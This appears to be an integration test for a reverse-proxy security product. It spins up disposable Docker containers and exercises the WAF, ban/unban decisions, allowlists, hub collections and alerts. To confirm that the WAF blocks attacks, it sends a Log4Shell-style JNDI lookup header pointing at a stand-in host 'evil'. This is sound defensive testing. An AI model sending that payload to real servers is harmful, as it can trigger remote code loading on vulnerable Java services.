import { expect, test } from "bun:test";
import { join } from "node:path";
import { AlertPageSchema, AppsecRulesSchema, DecisionSchema, HubStatusSchema, SessionInfoSchema, SetupStatusSchema, WafExclusionMutationResponseSchema } from "@npc/shared";
import { run } from "../adapters/spawn";
import { createTestLayout } from "../testing/fixtures";
import { SecurityStatusSchema } from "./area";

test.skipIf(process.env.NPC_INTEGRATION !== "1")("real rootless image: API decisions, allowlist, exclusion, hub and status on a disposable public-source network", async () => {
  const f = createTestLayout();
  const name = `npc-t25-integration-${process.pid}-${Date.now()}`, network = `${name}-net`;
  const image = process.env.NPC_TEST_IMAGE ?? "ghcr.io/evanlin1704/menshen:dev";
  const pins = await Bun.file(new URL("../../../image/versions.env", import.meta.url)).text();
  const curlImage = /^CURL_IMAGE='([^']+)'$/m.exec(pins)?.[1];
  if (!curlImage) throw new Error("Missing pinned curl image");
  const user = `${process.getuid?.() ?? 1000}:${process.getgid?.() ?? 1000}`;
  const docker = async (args: string[], timeoutMs = 30000) => {
    const result = await run(["/usr/bin/docker", ...args], { env: { PATH: "/usr/bin:/bin", DOCKER_CONFIG: "/tmp/npc-t2.5-docker" }, timeoutMs, maxOutputBytes: 2 * 1024 * 1024 });
    if (result.exitCode) throw new Error(`Docker integration command failed: ${result.stderr.slice(-2000)}`);
    return result.stdout;
  };
  let containerStarted = false, networkStarted = false;
  const pause = (ms: number) => new Promise((resolve) => setTimeout(resolve, ms));
  const api = async (path: string, method = "GET", body?: unknown): Promise<unknown> => {
    const args = ["run", "--rm", "--user", user, "--network", `container:${name}`, "-v", `${f.config.runDir}:/io`, curlImage,
      "curl", "--max-time", "20", "--fail-with-body", "-sS", "-X", method, "-b", "/io/cookies", "-c", "/io/cookies", "-H", "@/io/headers"];
    if (body !== undefined) { f.files.writeText(join(f.config.runDir, "body"), JSON.stringify(body)); args.push("-H", "Content-Type: application/json", "--data-binary", "@/io/body"); }
    const output = await docker([...args, `http://127.0.0.1:81/api/v1${path}`]); return output ? JSON.parse(output) as unknown : null;
  };
  const traffic = async (attack = false) => Number((await docker(["run", "--rm", "--network", network, "--ip", "198.19.25.7", curlImage,
    "curl", "--noproxy", "*", "--max-time", "10", "-sS", "-o", "/dev/null", "-w", "%{http_code}", "-H", "Host: security.integration.test",
      ...(attack ? ["-H", "X-Api-Version: ${jndi:ldap://evil/x}"] : ["-A", "npc-integration"]), "http://198.19.25.2:80/"])).trim());
  const untilStatus = async (status: number, attack = false, attempts = 20) => {
    for (let attempt = 0; attempt < attempts; attempt++) { if (await traffic(attack) === status) return; await pause(1000); }
    throw new Error(`nginx did not return ${status}`);
  };
  try {
    await docker(["network", "create", "--subnet", "198.19.25.0/24", network]); networkStarted = true;
    await docker(["run", "-d", "--name", name, "--user", user, "--read-only", "--cap-drop", "ALL", "--security-opt", "no-new-privileges",
      "--network", network, "--ip", "198.19.25.2", "--tmpfs", "/run:mode=1777", "--tmpfs", "/tmp:mode=1777", "-v", `${f.config.dataDir}:/data`, image]); containerStarted = true;
    f.files.writeText(join(f.config.runDir, "headers"), "");
    let ready = false;
    for (let attempt = 0; attempt < 25; attempt++) {
      try { ready = SetupStatusSchema.parse(await api("/setup/status")).required; }
      catch { }
      if (ready) break; await pause(1000);
    }
    if (!ready) throw new Error("A fresh disposable target did not become ready for setup");
    const session = SessionInfoSchema.parse(await api("/setup", "POST", { email: "integration@example.test", name: "Integration", password: "integration-password-12345" }));
    f.files.writeText(join(f.config.runDir, "headers"), `X-CSRF-Token: ${session.csrfToken}\n`);
    const host = await api("/proxy-hosts", "POST", { domainNames: ["security.integration.test"], forwardScheme: "http", forwardHost: "127.0.0.1", forwardPort: 81,
      certificateId: null, sslForced: false, http3: false, hstsEnabled: false, hstsSubdomains: false, allowWebsocketUpgrade: false,
      blockExploits: false, cachingEnabled: false, accessListId: null, advancedConfig: "", enabled: true, locations: [], wafMode: "block" });
    const { ProxyHostMutationResponseSchema } = await import("@npc/shared");
    const saved = ProxyHostMutationResponseSchema.parse(host); expect(saved.apply.status).toBe("applied");
    await untilStatus(200); expect(await traffic(true)).toBe(403);
    const exclusion = WafExclusionMutationResponseSchema.parse(await api(`/proxy-hosts/${saved.item.id}/waf-exclusions`, "POST", { kind: "path", value: "/", note: "Integration" }));
    expect(exclusion.apply.status).toBe("applied"); expect(await traffic(true)).toBe(200);
    await api(`/proxy-hosts/${saved.item.id}/waf-exclusions/${exclusion.item.id}`, "DELETE"); expect(await traffic(true)).toBe(403);
    const decision = DecisionSchema.parse(await api("/security/decisions", "POST", { value: "198.19.25.7", type: "ban", duration: "2m", reason: "Integration API" }));
    await untilStatus(403); await api(`/security/decisions/${decision.id}`, "DELETE"); await untilStatus(200);
    await api("/security/decisions", "POST", { value: "198.19.25.7", type: "ban", duration: "2m", reason: "Integration unban" });
    await untilStatus(403); expect(await api("/security/decisions/unban", "POST", { value: "198.19.25.7" })).toBeNull(); await untilStatus(200);
    await api("/security/allowlists/npc-private/entries", "POST", { value: "198.19.25.7", expiresAt: null, note: "Integration API" });
    await untilStatus(200, true, 65);
    await api("/security/allowlists/npc-private/entries/198.19.25.7", "DELETE");
    const hub = HubStatusSchema.parse(await api("/security/hub"));
    expect(hub.items.filter((item) => item.type === "collections")).toHaveLength(6);
    expect(AppsecRulesSchema.parse(await api("/security/appsec-rules")).some((rule) => rule.name === "crowdsecurity/base-config")).toBe(true);
    const range = DecisionSchema.parse(await api("/security/decisions", "POST", { value: "198.51.100.0/24", type: "ban", duration: "2m", reason: "" }));
    expect(range.value).toBe("198.51.100.0/24");
    expect(range.reason).toContain("manual 'ban'");
    expect(AlertPageSchema.parse(await api("/security/alerts?ip=198.51.100.0")).items.some((item) => item.scenario === range.reason)).toBe(true);
    expect(await api("/security/decisions/unban", "POST", { value: range.value })).toBeNull();
    const alerts = AlertPageSchema.parse(await api("/security/alerts?ip=198.19.25.7"));
    expect(alerts.items.some((alert) => alert.appsec?.matchedRules.includes("native_rule:944150"))).toBe(true);
    const status = SecurityStatusSchema.parse(await api("/security/status")); expect(status.running && status.lapi).toBe(true); expect(status.hosts.block).toBe(1);
    expect(status.geoip).toMatchObject({ available: false, edition: null, updatedAt: null });
    console.log("SECURITY API INTEGRATION PASS: public source; decision 403/delete 200; decision 403/unban 200; range unban 204; exclusion 403/200/403; allowlist payload 200; six seed collections; status counts + GeoIP");
  } finally {
    if (containerStarted) await docker(["rm", "-f", name]);
    if (networkStarted) await docker(["network", "rm", network]);
    f.cleanup();
  }
}, 180000);
